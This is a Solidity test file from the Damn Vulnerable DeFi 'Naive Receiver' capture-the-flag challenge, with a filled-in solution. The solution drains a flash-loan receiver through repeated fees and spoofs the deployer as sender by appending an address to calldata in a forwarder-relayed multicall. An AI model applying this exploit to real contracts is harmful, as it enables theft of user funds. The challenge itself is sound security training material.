// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {NaiveReceiverPool, Multicall, WETH} from "../../src/naive-receiver/NaiveReceiverPool.sol";
import {FlashLoanReceiver} from "../../src/naive-receiver/FlashLoanReceiver.sol";
import {BasicForwarder} from "../../src/naive-receiver/BasicForwarder.sol";

contract NaiveReceiverChallenge is Test {
    address deployer = makeAddr("deployer");
    address recovery = makeAddr("recovery");
    address player;
    uint256 playerPk;

    uint256 constant WETH_IN_POOL = 1000e18;
    uint256 constant WETH_IN_RECEIVER = 10e18;

    NaiveReceiverPool pool;
    WETH weth;
    FlashLoanReceiver receiver;
    BasicForwarder forwarder;

    modifier checkSolvedByPlayer() {
        vm.startPrank(player, player);
        _;
        vm.stopPrank();
        _isSolved();
    }

    /**
     * SETS UP CHALLENGE - DO NOT TOUCH
     */
    function setUp() public {
        (player, playerPk) = makeAddrAndKey("player");
        startHoax(deployer);

        // Deploy WETH
        weth = new WETH();

        // Deploy forwarder
        forwarder = new BasicForwarder();

        // Deploy pool and fund with ETH
        pool = new NaiveReceiverPool{value: WETH_IN_POOL}(address(forwarder), payable(weth), deployer);

        // Deploy flashloan receiver contract and fund it with some initial WETH
        receiver = new FlashLoanReceiver(address(pool));
        weth.deposit{value: WETH_IN_RECEIVER}();
        weth.transfer(address(receiver), WETH_IN_RECEIVER);

        vm.stopPrank();
    }

    function test_assertInitialState() public {
        // Check initial balances
        assertEq(weth.balanceOf(address(pool)), WETH_IN_POOL);
        assertEq(weth.balanceOf(address(receiver)), WETH_IN_RECEIVER);

        // Check pool config
        assertEq(pool.maxFlashLoan(address(weth)), WETH_IN_POOL);
        assertEq(pool.flashFee(address(weth), 0), 1 ether);
        assertEq(pool.feeReceiver(), deployer);

        // Cannot call receiver
        vm.expectRevert(bytes4(hex"48f5c3ed"));
        receiver.onFlashLoan(
            deployer,
            address(weth), // token
            WETH_IN_RECEIVER, // amount
            1 ether, // fee
            bytes("") // data
        );
    }

    /**
     * CODE YOUR SOLUTION HERE
     */
    function test_naiveReceiver() public checkSolvedByPlayer {
        _log("start");
        // 10 flash loans of 0 WETH "on behalf of" the receiver: each costs IT the 1 WETH fee,
        // and every fee is credited to deposits[feeReceiver] = deployer.
        bytes[] memory calls = new bytes[](11);
        for (uint256 i = 0; i < 10; i++) {
            calls[i] = abi.encodeCall(pool.flashLoan, (receiver, address(weth), 0, ""));
        }
        // 11th call: withdraw everything the DEPLOYER owns. The 20 bytes appended at the end are read by
        // _msgSender() as "the real sender" — because msg.sender is still the forwarder inside multicall.
        calls[10] = abi.encodePacked(
            abi.encodeCall(pool.withdraw, (WETH_IN_POOL + WETH_IN_RECEIVER, payable(recovery))),
            deployer                               // 20 bytes: the "real sender" _msgSender() will read
        );

        BasicForwarder.Request memory request = BasicForwarder.Request({
            from: player,
            target: address(pool),
            value: 0,
            gas: 30_000_000,
            nonce: forwarder.nonces(player),
            data: abi.encodeCall(pool.multicall, (calls)),
            deadline: block.timestamp + 1 days
        });
        bytes32 digest = keccak256(
            abi.encodePacked("\x19\x01", forwarder.domainSeparator(), forwarder.getDataHash(request))
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(playerPk, digest);
        forwarder.execute(request, abi.encodePacked(r, s, v));   // ONE transaction from the player
        _log("after 1 tx");
        console.log("player nonce", vm.getNonce(player));
    }

    function _log(string memory when) internal view {
        console.log(when);
        console.log("  receiver WETH         ", weth.balanceOf(address(receiver)));
        console.log("  pool WETH             ", weth.balanceOf(address(pool)));
        console.log("  deposits[deployer]    ", pool.deposits(deployer));
        console.log("  pool.totalDeposits    ", pool.totalDeposits());
        console.log("  recovery WETH         ", weth.balanceOf(recovery));
    }

    /**
     * CHECKS SUCCESS CONDITIONS - DO NOT TOUCH
     */
    function _isSolved() private view {
        // Player must have executed two or less transactions
        assertLe(vm.getNonce(player), 2);

        // The flashloan receiver contract has been emptied
        assertEq(weth.balanceOf(address(receiver)), 0, "Unexpected balance in receiver contract");

        // Pool is empty too
        assertEq(weth.balanceOf(address(pool)), 0, "Unexpected balance in pool");

        // All funds sent to recovery account
        assertEq(weth.balanceOf(recovery), WETH_IN_POOL + WETH_IN_RECEIVER, "Not enough WETH in recovery account");
    }
}
